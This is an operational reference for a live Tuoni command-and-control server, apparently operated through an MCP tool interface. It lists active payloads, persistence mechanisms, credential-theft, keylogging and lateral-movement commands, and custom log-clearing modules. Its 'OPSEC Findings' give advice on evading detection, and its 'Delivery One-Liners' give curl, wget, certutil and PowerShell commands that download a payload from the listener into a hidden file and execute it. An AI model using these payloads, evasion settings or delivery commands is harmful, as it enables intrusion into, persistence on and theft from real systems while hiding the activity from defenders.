# Tuoni C2 Reference

> Live reference grounded in deployed spoke state. Last verified: 2026-12-15.
> Generic docs at [docs.tuoni.io](https://docs.tuoni.io). This document covers
> what is **actually running**.
> Enriched with tuoni-mcp live schema queries, 2026-12-15.

## Deployment

| Property | Value |
|----------|-------|
| Version | 0.17.4 |
| Location | Docker Compose stack at `/srv/tuoni/` on Kali spoke |
| API port | 8443 (direct API, TLS) |
| Client port | 12702 (nginx/Nuxt frontend proxy) |
| MCP server | `tuoni-mcp` (shell-dot/tuoni-mcp, pip editable) |
| MCP profiles | `agent-ops,access,discovery,authoring,administration` (69 ops enabled) |
| Auth | Basic Auth header → JWT (v2 API) |
| Script engine | **Enabled** (`ENABLE_SCRIPTING`) |
| Agent auto-deactivate | Disabled (`KEEP_ACTIVE`) |
| Operator authorities | MANAGE_DISCOVERY, MANAGE_LISTENERS, SEND_COMMANDS, MANAGE_AGENTS, MANAGE_PAYLOADS, MANAGE_USERS, MODIFY_FILES, MANAGE_JOBS, VIEW_RESOURCES |

## Listeners

### Active Listener

One active listener. See [OPSEC Findings](#opsec-findings) for improvement areas.

| Property | Value |
|----------|-------|
| Name | `HTTPS-Listener` (id=1) |
| Plugin | `shelldot.listener.agent-reverse-http` |
| Port | 443, bound 0.0.0.0 |
| HTTPS | Enabled, self-signed EC P-256, CN=`localhost` |
| httpCallbacks | Single host entry (see OPSEC note below) |
| getUri | `/get` |
| postUri | `/post` |
| stagedUri | `/payload` (query param: `payloadId`) |
| fileStorageUri | `/files/` |
| metadataCookieName | `JWT_SESSION` |
| Sleep | 5s base + 5s random jitter |
| instantResponses | `true` |

### Available Listener Plugins (8)

All Tuoni v0.17.4 built-in. Only HTTP listener is currently instantiated.

| Plugin ID | Type | Notes |
|-----------|------|-------|
| `shelldot.listener.agent-reverse-http` | HTTPS/HTTP | **In use**. Domain fronting support via `hostHeaders[]` |
| `shelldot.listener.agent-reverse-dns` | DNS | C2 over DNS A/TXT records. Good for sleeper agents |
| `shelldot.listener.agent-reverse-tcp` | Reverse TCP | Raw TCP, custom handshake bytes, low OPSEC |
| `shelldot.listener.generic-reverse-tcp` | Reverse shell | nc-style (10MB buffer), no OPSEC |
| `shelldot.listener.external-ws` | WebSocket | **EXPERIMENTAL**. JWT auth optional, user-scoped agents |
| `shelldot.listener.relay-agent-bind-smb` | SMB bind relay | Named pipe relay. Zero external traffic |
| `shelldot.listener.relay-agent-bind-tcp` | TCP bind relay | Agent-to-agent peer comms |
| `shelldot.listener.relay-agent-reverse-tcp` | TCP reverse relay | Relay chain support, requires `relayAgentGuid` |

### Listener Plugin Schemas (from `tuoni_listener_plugin_get`)

#### HTTP/HTTPS Listener

**Plugin ID:** `shelldot.listener.agent-reverse-http`

| Field | Type | Required | Default | Description |
|-------|------|----------|---------|-------------|
| `port` | int (1-65535) | Yes | 8080 | Agent callback port |
| `bindToPort` | int (1-65535) | No | Same as `port` | Actual bind port (reverse proxy) |
| `bindAddress` | string | No | `0.0.0.0` | Bind address |
| `httpCallbacks` | array | Yes | — | Callback groups (baked into payload) |
| `getUri` | string | Yes | `/get` | Agent polling path (GET) |
| `postUri` | string | Yes | `/post` | Agent data path (POST) |
| `stagedUri` | string\|null | No | `/payload` | Staged payload download path |
| `stagedUriPayloadId` | string\|null | No | `payloadId` | Staged URI query param name |
| `filename` | string\|null | No | null | Content-Disposition template |
| `fileStorageUri` | string\|null | No | `/files/` | File hosting base path |
| `metadataCookieName` | string | Yes | — | Agent metadata cookie name |
| `metadataPrefix` | string | Yes | — | Metadata encoding prefix |
| `metadataSuffix` | string | Yes | — | Metadata encoding suffix |
| `https` | bool | Yes | true | Enable HTTPS |
| `startTime` | datetime\|null | No | null | Delayed start time |
| `sleep` | int (0-2147483647) | Yes | 5 | Base sleep seconds |
| `sleepRandom` | int (0-2147483647) | No | 5 | Jitter seconds |
| `headers` | array\|null | No | null | Custom response headers `[{name, value}]` |
| `instantResponses` | bool | No | true | Respond immediately |
| `webProxy` | string\|null | No | null | Upstream proxy URL |
| `webProxyUsername` | string\|null | No | null | Proxy auth user |
| `webProxyPassword` | string\|null | No | null | Proxy auth pass |
| `webProxyWindowsAuth` | bool\|null | No | null | Windows proxy auth |
| `keepConnectionsAlive` | bool\|null | No | true | HTTP keep-alive |
| `httpSpecificMetadataHeader` | string\|null | No | null | Custom metadata header |
| `tls` | object | No | {} | `{keystorePassword, keystoreAlias}` for PKCS#12 |

**httpCallbacks item:**

| Field | Type | Required | Default | Description |
|-------|------|----------|---------|-------------|
| `hosts` | string[] (min 1) | Yes | — | Agent connect addresses (baked into binary) |
| `hostsRotation` | object\|null | No | null | Host failover/rotation rules |
| `sleep` | int | No | Listener sleep | Per-group sleep override |
| `sleepRandom` | int | No | Listener jitter | Per-group jitter override |
| `hostHeaders` | string[] | No | [] | Domain fronting Host headers |
| `hostHeaderRotation` | object\|null | No | null | Header rotation rules |

**Rotation types:** `FAILOVER` (after N consecutive failures), `ROTATE` (after N total), `RANDOM` (1/N probability).
**Rotation units:** `TRIES`, `SECONDS`, `MINUTES`, `HOURS`.

#### DNS Listener

**Plugin ID:** `shelldot.listener.agent-reverse-dns`

| Field | Type | Required | Default | Description |
|-------|------|----------|---------|-------------|
| `port` | int (1-65535) | Yes | 53 | DNS listen port |
| `bindToPort` | int | No | Same as `port` | Actual bind port |
| `dnsCallbacks` | array | Yes | — | DNS callback groups |
| `dnsCallbacks[].domains` | string[] (min 1) | Yes | — | DNS domains for resolution |
| `dnsCallbacks[].domainsRotation` | object\|null | No | null | Domain rotation rules |
| `dnsCallbacks[].sleep` | int | No | Listener sleep | Per-group sleep |
| `dnsCallbacks[].sleepRandom` | int | No | 5 | Per-group jitter |
| `dnsCallbacks[].resolver` | string\|null | No | null | Custom DNS resolver |
| `startTime` | datetime\|null | No | null | Delayed start |
| `sleep` | int | Yes | 5 | Base sleep seconds |
| `sleepRandom` | int | No | 5 | Jitter seconds |
| `instantResponses` | bool | No | true | Immediate response |
| `maxRequestPerCycle` | int | No | 16 | Max DNS requests per cycle |
| `maxIpsPerResponse` | int | No | 32 | Max IPs per response |
| `requestType` | enum | No | `A` | DNS record type: `A` or `TXT` |

**OPSEC:** DNS C2 requires authoritative delegation to Tuoni. Lower bandwidth
but harder to detect under aggressive HTTP inspection. `TXT` records carry more
data per request than `A` records.

#### Reverse TCP Listener

**Plugin ID:** `shelldot.listener.agent-reverse-tcp`

| Field | Type | Required | Default |
|-------|------|----------|---------|
| `hosts` | string[] (min 1) | Yes | — |
| `port` | int (1-65535) | Yes | 5555 |
| `handshakeBytes` | base64 string | No | "" |
| `startTime` | datetime\|null | No | null |
| `bindToPort` | int | No | Same as `port` |
| `bindAddress` | string | No | `0.0.0.0` |

#### WebSocket External Listener

**Plugin ID:** `shelldot.listener.external-ws` (EXPERIMENTAL)

| Field | Type | Required | Default | Description |
|-------|------|----------|---------|-------------|
| `host` | string\|null | No | null (all interfaces) | Bind address |
| `port` | int (1-65535) | Yes | 8123 | WebSocket port |
| `contextPath` | string | No | `/` | Context path |
| `restrictDataToUser` | bool | No | false | User-scoped agents (requires JWT) |
| `requireJwtAuthentication` | bool | No | — | Enable JWT auth |

#### Reverse Shell Listener

**Plugin ID:** `shelldot.listener.generic-reverse-tcp`

| Field | Type | Required | Default |
|-------|------|----------|---------|
| `port` | int (1-65535) | Yes | 4444 |
| `inputBufferSize` | int (1024-2147483647) | No | 10485760 (10 MB) |
| `parseShellContextMetadata` | bool | No | true |

#### Relay Listeners

**SMB Bind** (`shelldot.listener.relay-agent-bind-smb`):

| Field | Default | Description |
|-------|---------|-------------|
| `pipename` | `tuoni` | Named pipe name on target |

**TCP Bind** (`shelldot.listener.relay-agent-bind-tcp`): `port` (required, default 1234).

**Reverse TCP Relay** (`shelldot.listener.relay-agent-reverse-tcp`):

| Field | Type | Required | Default |
|-------|------|----------|---------|
| `relayAgentGuid` | UUID | Yes | — |
| `hosts` | string[] (min 1) | Yes | — |
| `port` | int (1-65535) | Yes | 5555 |
| `handshakeBytes` | base64 | No | "" |
| `startTime` | datetime\|null | No | null |

## Payloads

### Active Payloads (6)

All payloads use encrypted communication and are bound to listener id=1.

| ID | Name | Template | OS/Arch | Purpose | Created |
|----|------|----------|---------|---------|---------|
| 1 | `kali-self-agent` | linux-x64 | Linux x64 | Kali self-beacon for MCP operations | 2026-11-27 |
| 2 | `amsi-test-mail-mps` | windows-x64 | Windows x64 | AMSI testing payload (DLL method: "bob") | 2026-11-29 |
| 3 | `persist-{{ spoke }}-cron-*` | linux-x64 | Linux x64 | persist-swarm: cron mechanism. Padding ~155MB, wait 14s | 2026-12-02 |
| 4 | `persist-{{ spoke }}-systemd-*` | linux-x64 | Linux x64 | persist-swarm: systemd mechanism. Padding ~160MB, wait 8s | 2026-12-02 |
| 5 | `persist-{{ spoke }}-bashrc-*` | linux-x64 | Linux x64 | persist-swarm: bashrc mechanism. Padding ~140MB, wait 11s | 2026-12-02 |
| 6 | `www-mil-chatbot-rce` | linux-x64 | Linux x64 | RCE payload for www-mil attack chain. Full metadata | 2026-12-15 |

### Payload Plugins (5 plugins, 8 templates)

| Plugin ID | Platform | Templates |
|-----------|----------|-----------|
| `shelldot.payload.default` | Windows | `windows-x64`, `windows-x86` |
| `shelldot.payload.linux` | Linux | `linux-x64` |
| `shelldot.payload.mac` | macOS | `mac-arm64`, `mac-x64` |
| `shelldot.payload.bsd` | BSD | `bsd-x64` |
| `shelldot.payload.commercial` | Windows | `commercial-windows-x64`, `commercial-windows-x86` |

### Template Schemas (from `tuoni_payload_template_get`)

#### Windows x64 (`shelldot.payload.windows-x64`)

**Types:** `EXECUTABLE`, `DEBUG_EXECUTABLE`, `SERVICE`, `DLL`, `SHELLCODE`

| Field | Type | Required | Default | Description |
|-------|------|----------|---------|-------------|
| `type` | enum | Yes | — | Payload format |
| `paddingSize` | int | No | 0 | NULL bytes for size inflation |
| `initialWait` | int | No | 0 | Seconds before first callback |
| `dllMethodName` | string | No | `bob` | DLL export name |
| `guardrails` | array | No | [] | Pre-execution conditions |
| `mutex` | string | No | "" | Single-instance mutex |

**Guardrails:** `DomainExists`, `DomainNotExists`, `TimeBefore`, `TimeAfter`.

#### Linux x64 (`shelldot.payload.linux-x64`)

**Types:** `EXECUTABLE`, `DEBUG_EXECUTABLE`, `LIBRARY`

| Field | Type | Required | Default | Description |
|-------|------|----------|---------|-------------|
| `type` | enum | Yes | — | Payload format |
| `customTemplate` | string | No | null | Custom template filename/URL |
| `metadataFields` | object | No | all true (except ipv6/interface) | Per-field metadata control (16 booleans) |
| `initialWait` | int | No | 0 | Seconds before first callback |
| `disableMemFd` | bool | No | false | Disable memfd_create fileless execution |
| `pluginLoadingDirectory` | string | No | "" | Plugin load directory |
| `mutex` | string | No | "" | Single-instance mutex |
| `autoDestructDate` | string | No | "" | Auto-destruction ISO date |
| `paddingSize` | int | No | 0 | NULL bytes for size inflation |

**Metadata fields** (16 booleans, all true by default except `ipv6Addresses` and
`interfaceName`): username, processName, processId, workingDirectory,
operatingSystem, osMajorVersion, osMinorVersion, hostname, processArchitecture,
operatingSystemArchitecture, ansiCodePage, integrity, macAddress, ipv4Addresses,
ipv6Addresses, interfaceName.

#### macOS (`shelldot.payload.mac-arm64`, `shelldot.payload.mac-x64`)

**Types:** `EXECUTABLE`, `DEBUG_EXECUTABLE`

Same fields as Linux x64 except no `disableMemFd`. Both ARM64 and x64 architectures.

#### BSD x64 (`shelldot.payload.bsd-x64`)

**Types:** `EXECUTABLE`, `DEBUG_EXECUTABLE`

Same fields as macOS templates.

#### Commercial Windows x64 (`shelldot.payload.commercial-windows-x64`)

**Types:** `EXECUTABLE`, `DEBUG_EXECUTABLE`, `SERVICE`, `DLL`, `SHELLCODE`

Extends default Windows template with evasion and execution control:

| Field | Type | Default | Description |
|-------|------|---------|-------------|
| `startupAmsiBypassMethod` | enum | `None` | `None`, `PatchAmsiScanBuffer`, `PatchAmsiScanBufferDelayedThreaded`, `HwBreakpoint`, `PatchClrPtr` |
| `startupEtwBypassMethod` | enum | `None` | `None`, `PatchEtwEventWrite`, `PatchEtwEventWriteDelayedThreaded`, `HwBreakpoint` |
| `sleepMethod` | enum | `Sleep` | `Sleep`, `StdSleep`, `WaitableTimer`, `WaitForEvent` |
| `disableAmsiBypassInShellcodes` | bool | true | Disable AMSI bypass in shellcode injection |
| `notUseDotNetLoader` | bool | false | Skip .NET loader |
| `unloadAppDomain` | bool | false | Unload AppDomain after .NET execution |
| `dllInternalName` | string | "" | Custom DLL internal name |
| `randomnessSeed` | int | 0 | Payload randomization seed |
| `startupNopOperationCount` | int | 0 | NOP operations at startup (timing evasion) |
| `rweSectionSize` | int | — | RWE section size |

**Execution context** (`execTypeNew`, `execTypeExisting`, `execTypeSelf`):

| Field | Type | Default | Description |
|-------|------|---------|-------------|
| `allocMethod` | enum | `VirtualAlloc` | `VirtualAlloc`, `VirtualAllocNuma`, `NtAllocateVirtualMemory`, `NtAllocateMapView` (self also: `NtAllocateDllMap`) |
| `execMethod` | enum | `CreateThreadEx` | `CreateThreadEx`, `NtCreateThreadEx`, `RtlCreateUserThread` (self: `Direct`) |
| `drippingSize` | int | 0 | Write in N-byte chunks |
| `protectRwRwe` | bool | false | RW→RWE protection transition |
| `dripAlloc` | bool | false | Allocate in drips |
| `dripProtectRwRwe` | bool | false | Drip protection transitions |
| `sleepBetweenDrippings` | int | 0 | Delay between drip writes (ms) |
| `sleepBetweenAllocExec` | int | 0 | Delay between alloc and exec |
| `sleepBetweenAllocProtect` | int | 0 | Delay between alloc and protect |
| `sleepBetweenAllocWrite` | int | 0 | Delay between alloc and write |
| `allocOnOtherThread` | bool | false | Allocate from different thread |
| `protectOnOtherThread` | bool | false | Protect from different thread |
| `writeOnOtherThread` | bool | false | Write from different thread |
| `shellcodeEncoding` | int | 0 | Shellcode encoding scheme |
| `shellcodePadding` | int | 0 | Shellcode padding |

**Extended guardrails** (adds `EnvSecret`): `DomainExists`, `DomainNotExists`,
`TimeBefore`, `TimeAfter`, `EnvSecret`.

**Obfuscation types:** `NONE`, `LIGHT_OBFUSCATION`, `SINGLE_NOP`, `GARBAGE_CODE`.

**Embedded listener types:** `NONE`, `HTTP`.

**Exec unit type ordering:** `SHELLCODE_NATIVE`, `NATIVE_LIB`, `DOTNET_DLL`, `DOTNET_EXE`.

### Payload Creation Workflow (via MCP)

```
1. tuoni_payload_plugins_list          → list 5 available plugins
2. tuoni_payload_plugin_templates_list → list templates for plugin (8 total)
3. tuoni_payload_template_get          → read config schema + examples
4. tuoni_payload_create                → create payload (returns payload_id)
5. tuoni_payload_get                   → verify payload status (ACTIVE)
```

### Payload Delivery Workflow (via MCP)

**For staged URI delivery:**
```
1. tuoni_listener_get(listener_id)   → read stagedUri, stagedUriPayloadId, port
2. tuoni_payload_get(payload_id)     → verify ACTIVE, bound to listener
3. Construct URL: https://<listener_ip>:<port>/<stagedUri>?<stagedUriPayloadId>=<payload_id>
4. Deliver to target via RCE channel (curl -k, wget --no-check-certificate)
```

**For API download + transfer:**
```
1. tuoni_payload_download(payload_id) → get authenticated download URL
2. Download binary to operator workstation
3. Transfer to target via available channel
4. Execute on target
```

## Agents

### Active Agents (1)

| Property | Value |
|----------|-------|
| Hostname | Kali spoke (self-agent) |
| User | `rt` |
| Process | `/tmp/kali-self-agent` |
| OS | Linux x64, kernel 7.x |
| Agent type | `LIN` (Linux native) |
| Integrity | Medium |
| First registered | 2026-11-27 |
| Last callback | 2026-12-15 (active) |
| Payload | id=1 (`kali-self-agent`) |

### Agent Capabilities (Linux Native)

Supported native commands on Linux agent:

| Command | Status | Notes |
|---------|--------|-------|
| `SH` | Supported | Shell execution (primary Linux command method) |
| `RUN` | Supported | Execute binary |
| `LS` | Supported | Directory listing |
| `PS` | Supported | Process listing |
| `CD` | Supported | Change directory |
| `CHMOD` | Supported | File permissions |
| `JOBS` | Supported | Background job management |
| `DIE` | Supported | Agent termination |
| `CONNECTION_CONF` | Supported | Modify connection settings |
| `METADATA_FIELDS_*` | Supported | Enable/disable/report metadata fields |

Unsupported on Linux: `CMD`, `POWERSHELL`, `BOF`, `RUN_AS`, all `TOKEN_*`, all `OVERRIDE_*`.

Execution unit types: `NATIVE_LIB` (self-process only). No cross-process injection support on Linux.

## Command Plugins — Complete Reference (88 Commands)

### Installed Plugins (5)

All shelldot vendor, v0.17.4, all enabled.

| Plugin ID | Name | Commands | Scope |
|-----------|------|----------|-------|
| `shelldot.commands.enterprise` | Enterprise commands | 13 | Advanced post-exploitation |
| `shelldot.commands.fs` | FS commands | 9 | File system operations |
| `shelldot.commands.native` | Native commands | 34 | Core agent control |
| `shelldot.commands.net` | NET commands | 4 | Network operations |
| `shelldot.commands.os` | OS commands | 28 | OS-level operations |

#### Enterprise Commands (13) — `shelldot.commands.enterprise`

| Command | Description | Key Configuration |
|---------|-------------|-------------------|
| `amsi-bypass` | Disable AMSI in a process | — |
| `env-var-set` | Set environment variable | — |
| `env-var-unset` | Remove environment variable | — |
| `keylogger` | Keystroke capture | — |
| `kill` | Kill process | — |
| `load-dll` | Run native DLL method in memory | — |
| `load-elf` | Run Linux executable in memory | — |
| `load-pe` | Run PE in memory | `commandline`, `imageName`, `maxWaitTime` (300s), `localExecutable`, file: `executable` |
| `memory-layout` | Process memory map | — |
| `mimikatz` | In-memory mimikatz | `command` (required, e.g. `sekurlsa::logonpasswords`) |
| `screen-tracker` | Periodical screenshots | — |
| `suspend` | Suspend process | — |
| `webcam` | Webcam capture | — |

#### FS Commands (9) — `shelldot.commands.fs`

| Command | Description |
|---------|-------------|
| `cp` | Copy file/directory on target |
| `download` | Download file from target |
| `mkdir` | Create directory |
| `mv` | Move file/directory |
| `rm` | Remove file/directory |
| `rmdir` | Delete directory |
| `timestomp` | Change file MAC times (from existing file or custom values) |
| `upload` | Upload file to target |
| `upload-payload` | Upload payload to target filesystem |

#### Native Commands (34) — `shelldot.commands.native`

| Command | Description | Key Configuration |
|---------|-------------|-------------------|
| `bof` | Run Beacon Object File | `method`, `inputArgs[]`, `inputArgsEncoding` (UTF8\|UTF16LE), `inputAsBytes` (base64), `designated_thread`, `keep_in_memory`, `pack_format`, `pack_args[]`, file: `bofFile` |
| `cd` | Change directory | — |
| `chmod` | Change file permissions | — |
| `cmd` | Run in cmd.exe | — |
| `connection-conf` | Update agent connection config | `listenerConfiguration` (object), `listenerId` (int), `listenerPluginId` (string) |
| `die` | Kill agent | — |
| `jobs` | List running commands | — |
| `ls` | List directory (native API, no disk touch) | — |
| `metadata-fields-disable` | Disable metadata fields | — |
| `metadata-fields-enable` | Enable metadata fields | — |
| `metadata-fields-report` | Report metadata config | — |
| `override-list` | List loaded override DLLs | — |
| `override-load` | Upload DLL for overrides | — |
| `override-set` | Override core agent functionality | — |
| `override-unload` | Unload override DLL | — |
| `override-unset` | Remove override | — |
| `powershell` | Run in PowerShell | — |
| `privilege-disable` | Disable token privilege | — |
| `privilege-enable` | Enable token privilege | — |
| `privilege-list` | List token privileges | — |
| `ps` | Process list | — |
| `run` | Run executable | — |
| `run-as` | Run as other user (username+password) | — |
| `sh` | Run in sh | — |
| `shutdown` | Shutdown/reboot machine | — |
| `sleep` | Change agent sleep time | — |
| `sleep-until` | Sleep until specific time | — |
| `token-del` | Delete token from store | — |
| `token-del-all` | Delete all tokens | — |
| `token-from-handle` | Use handle as token | — |
| `token-list` | List tokens | — |
| `token-make` | Make token (username+password) | — |
| `token-steal` | Steal token from process | — |
| `token-use` | Use token from store | — |

#### NET Commands (4) — `shelldot.commands.net`

| Command | Description | Key Configuration |
|---------|-------------|-------------------|
| `netinfo` | Windows network interfaces, routes, neighbors, connections, DNS | — |
| `portscan` | Network port scan | `ips` (required, CIDR/ranges), `ports` (required), `hostDiscovery` (ARP\|ICMP\|NONE), `timeout` (ms), `threads` (1-256), `hostnameResolving` (DNS\|NETBIOS\|ANY\|NONE) |
| `rportfwd` | Reverse port forwarding through C2 | `bindIp`, `bindPort` (required), `forwardHost` (required), `forwardPort` (required) |
| `socks5` | SOCKS5 proxy | `port` (required, 1-65535) |

#### OS Commands (28) — `shelldot.commands.os`

| Command | Description | Key Configuration |
|---------|-------------|-------------------|
| `execute-assembly` | Execute C# assembly | `parameters[]`, file: `executable` (required) |
| `inject` | Shellcode injection | file: `shellcode` (required), use execConf for method |
| `jump-service` | Lateral move via service manager (psexec-like) | `target` (required), `payloadId` (SERVICE), `copyMethod` (NONE\|SMB), `copyPath`, `servicePath`, `serviceName`, `serviceDisplayName`, `cleanup` (true), `username`, `password` |
| `jump-ssh` | Lateral move via SSH | `target` (required), `payloadId`, `copyMethod` (NONE\|SMB\|SCP), `authMechanism` (CLASSIC\|NTLM\|KERBEROS), `username`, `password`, file: `privateKeyPEM` |
| `jump-winrm` | Lateral move via WinRM | `target` (required) |
| `jump-wmi` | Lateral move via WMI | `target` (required), `payloadId` (EXE), `copyMethod` (NONE\|SMB), `cmdline`, `username`, `password` |
| `powerpick` | PowerShell without powershell.exe | — |
| `procinfo` | Agent process info | — |
| `reg-copy` | Copy registry key tree | — |
| `reg-delete` | Delete registry key/value | — |
| `reg-get` | Get registry values | — |
| `reg-list` | List registry subkeys/values | — |
| `reg-search` | Search registry names/data | — |
| `reg-set` | Set registry value | — |
| `remote-exec-service` | Remote exec via service manager | — |
| `remote-exec-ssh` | Remote exec via SSH | — |
| `remote-exec-winrm` | Remote exec via WinRM | — |
| `remote-exec-wmi` | Remote exec via WMI | — |
| `remote-upload-scp` | Upload file via SCP | — |
| `screenshot` | Take screenshot | — |
| `spawn` | Spawn payload in agent | `payloadId` (required, SHELLCODE type), `encryptedCommunication` (true) |
| `svc-create` | Create Windows service | — |
| `svc-delete` | Delete Windows service | — |
| `svc-list` | List Windows services | — |
| `svc-modify` | Modify Windows service | — |
| `svc-query` | Query Windows service | — |
| `svc-start` | Start Windows service | — |
| `svc-stop` | Stop Windows service | — |

### Lateral Movement Summary

| Method | Command | Copy Methods | Payload Type | Protocol |
|--------|---------|-------------|--------------|----------|
| WMI | `jump-wmi` | NONE, SMB | EXECUTABLE | DCOM/RPC |
| SSH | `jump-ssh` | NONE, SMB, SCP | EXECUTABLE | SSH (password, key, NTLM, Kerberos) |
| Service Manager | `jump-service` | NONE, SMB | SERVICE | RPC (psexec-like) |
| WinRM | `jump-winrm` | — | — | WinRM/WS-Management |

### Remote Execution (no agent landing)

| Command | Protocol |
|---------|----------|
| `remote-exec-wmi` | DCOM/RPC |
| `remote-exec-service` | RPC/Service Manager |
| `remote-exec-winrm` | WinRM |
| `remote-exec-ssh` | SSH |
| `remote-upload-scp` | SCP (file transfer only) |

### Command Aliases

No active aliases configured (0 from `tuoni_aliases_list`). Aliases are shortcuts
to base templates with fixed configuration — use `tuoni_alias_create` to set up
frequently-used command configurations.

## TSE Command Templates (Custom Modules)

107 total command templates available. Custom TSE DynamicAlias modules from
`tuoni-plugins` repo are deployed to `/srv/tuoni/data/scripts/` and hot-reload
without restart.

### Custom Attack Modules (19 TSE templates)

Cross-reference with `tuoni-plugins` repo. All 12 core modules are dual-platform
(Windows + Linux). Use template **names** (not UUIDs) for `send_command`.

| Template | MITRE Tactic | File |
|----------|-------------|------|
| `net-recon` | Discovery | `tuoni_net_recon.py` |
| `ad-enum` | Discovery | `tuoni_ad_enum.py` |
| `host-id` | Discovery | (silent enum + cred harvest) |
| `vuln-assess` | Discovery | (vulnerability assessment) |
| `cred-dump` | Credential Access | `tuoni_cred_dump.py` |
| `collect-intel` | Collection | `tuoni_collect_intel.py` |
| `exfil-stage` | Exfiltration | `tuoni_exfil_stage.py` |
| `ioc-cleanup` | Defense Evasion | `tuoni_ioc_cleanup.py` |
| `log-clear` | Defense Evasion | `tuoni_log_clear.py` |
| `payload-gen` | Execution | `tuoni_payload_gen.py` |
| `get-system` | Privilege Escalation | `tuoni_get_system.py` |
| `lateral-move` | Lateral Movement | `tuoni_lateral_wmi.py` |
| `persist-swarm` | Persistence | `tuoni_persist_swarm.py` |
| `route-hijack` | Lateral Movement | `tuoni_route_hijack.py` |
| `agent-watcher` | Collection | (agent monitoring) |
| `screen-tracker` | Collection | (screen capture monitoring) |

Additional enterprise/built-in templates surfaced as global scope:
`connect-smb`, `connect-tcp`, `reverse-shell-communication`, `tcp-reverse-relay`

## TLS Configuration

| Setting | Value |
|---------|-------|
| Cert type | Self-signed |
| Key type | Elliptic Curve (P-256) |
| Common Name | `localhost` |
| Available key types | EC P-256, RSA 2048 |

Custom certificates loaded via PKCS#12 keystore (`tls.keystorePassword`,
`tls.keystoreAlias`) in listener configuration.

## OPSEC Findings

### Critical

1. **Hostname in httpCallbacks**: Listener callbacks reference the spoke hostname
   directly (e.g., `{{ kali_hostname }}.{{ domain }}`). This reveals the Kali
   box identity in all C2 traffic. **Remediation**: Use grey-net IP address or a
   domain redirect that does not reveal the C2 host's identity.

2. **Single listener architecture**: Only one HTTPS listener active. Single point
   of failure and single signature for detection. **Remediation**: Deploy SMB bind
   relay for internal lateral movement (zero external traffic), and consider DNS
   listener for sleeper agents.

### High

3. **Default URI patterns**: `/get`, `/post`, `/payload`, `/files/` are
   recognizable Tuoni defaults. Network signatures exist for these patterns.
   **Remediation**: Customize to blend with legitimate traffic (e.g.,
   `/api/v2/telemetry`, `/static/`, `/cdn/assets/`).

4. **Self-signed TLS with CN=localhost**: JA3/JA3S fingerprintable. CN mismatch
   with callback hostname. **Remediation**: Use Let's Encrypt or custom CA cert
   with matching CN. PKCS#12 keystore supported in listener config.

### Medium

5. **Cookie name `JWT_SESSION`**: Custom but still suggests JWT-based C2.
   **Remediation**: Use common cookie names (`__cf_bm`, `_ga`, `PHPSESSID`).

6. **Large persist payload padding**: 140-168MB padding on persistence payloads.
   Hash-unique but may trigger AV heuristics for oversized binaries on disk.
   Consider whether target environments scan for file size anomalies.

7. **Self-agent runs from `/tmp/`**: Process visible in `ps` with identifiable
   path. Expected for dev spoke but would be an IOC in target environments.

8. **Default SMB relay pipe name**: `shelldot.listener.relay-agent-bind-smb`
   defaults to pipe name `tuoni`. Identifiable to defenders. **Remediation**:
   Change to common Windows pipe names (`spoolss`, `netlogon`, `samr`).

### Informational

9. **connectionIp 127.0.0.1**: Loopback for self-agent callback. Expected
   behavior — Docker networking routes through localhost.

10. **instantResponses enabled**: Faster beaconing but potentially more
    detectable traffic pattern vs. delayed responses.

11. **Commercial payload defaults not hardened**: AMSI/ETW bypass methods default
    to `None`, sleep method defaults to `Sleep`, allocation defaults to
    `VirtualAlloc`. All are the most detectable options. **Remediation**: For
    operational payloads, configure `startupAmsiBypassMethod`, `startupEtwBypassMethod`,
    `sleepMethod`, and `execTypeNew.allocMethod` per target environment.

## Delivery Mechanisms

Payload delivery paths identified from listener configuration:

1. **Staged URI download**: `https://{{ listener_host }}/payload?payloadId=<id>`
   Direct HTTPS download of staged payload binary.

2. **File storage**: `https://{{ listener_host }}/files/<path>`
   Hosted file serving for tooling and secondary payloads.

3. **Upload-payload command**: Via `upload-payload` FS command template.
   Push payload to target through existing agent session.

No hosted files currently served (empty hosted files list).

### Delivery One-Liners (Template)

**Linux target (curl):**
```bash
curl -sk https://<LISTENER_IP>:<PORT>/<STAGED_URI>?<PARAM>=<PAYLOAD_ID> -o /tmp/.<COVER> && chmod +x /tmp/.<COVER> && /tmp/.<COVER> &
```

**Linux target (wget):**
```bash
wget --no-check-certificate -qO /tmp/.<COVER> 'https://<LISTENER_IP>:<PORT>/<STAGED_URI>?<PARAM>=<PAYLOAD_ID>' && chmod +x /tmp/.<COVER> && /tmp/.<COVER> &
```

**Windows target (curl.exe):**
```cmd
curl.exe -k https://<LISTENER_IP>:<PORT>/<STAGED_URI>?<PARAM>=<PAYLOAD_ID> -o %TEMP%\<COVER>.exe && %TEMP%\<COVER>.exe
```

**Windows target (certutil fallback):**
```cmd
certutil -urlcache -split -f https://<LISTENER_IP>:<PORT>/<STAGED_URI>?<PARAM>=<PAYLOAD_ID> %TEMP%\<COVER>.exe && %TEMP%\<COVER>.exe
```

**Windows target (PowerShell fallback):**
```powershell
Invoke-WebRequest -Uri "https://<LISTENER_IP>:<PORT>/<STAGED_URI>?<PARAM>=<PAYLOAD_ID>" -OutFile "$env:TEMP\<COVER>.exe" -SkipCertificateCheck; Start-Process "$env:TEMP\<COVER>.exe"
```

Variables read from live Tuoni config via MCP, never hardcoded:
- `LISTENER_IP` — from listener config or grey-net IP
- `PORT` — from `tuoni_listener_get` → `port`
- `STAGED_URI` — from `tuoni_listener_get` → `stagedUri`
- `PARAM` — from `tuoni_listener_get` → `stagedUriPayloadId`
- `PAYLOAD_ID` — from `tuoni_payload_create` or `tuoni_payloads_list`
- `COVER` — per RT-SIG-003 (platform-appropriate cover name)

## MCP Integration

### MCP Tool Reference

**Read operations (safe):**
- `tuoni_capabilities` — profiles, limits, backend version
- `tuoni_listeners_list` / `tuoni_listener_get(listener_id)` — listeners
- `tuoni_listener_plugins_list` / `tuoni_listener_plugin_get(plugin_id)` — 8 listener plugin schemas
- `tuoni_payloads_list` / `tuoni_payload_get(payload_id)` — payloads
- `tuoni_payload_download(payload_id)` — authenticated download URL
- `tuoni_payload_plugins_list` / `tuoni_payload_plugin_templates_list(plugin_id)` — 5 plugins, 8 templates
- `tuoni_payload_template_get(template_id)` — payload template schema
- `tuoni_agents_list` / `tuoni_agent_get(agent_guid)` — agents
- `tuoni_settings_get_all` / `tuoni_setting_get` — server settings
- `tuoni_command_plugins_list` — 5 command plugins
- `tuoni_command_plugin_commands_list(plugin_id)` — commands per plugin
- `tuoni_command_plugin_command_get(plugin_id, template_id)` — command schema
- `tuoni_aliases_list` / `tuoni_alias_get` — command aliases
- `tuoni_hosts_list` / `tuoni_services_list` / `tuoni_credentials_list` — discovery data
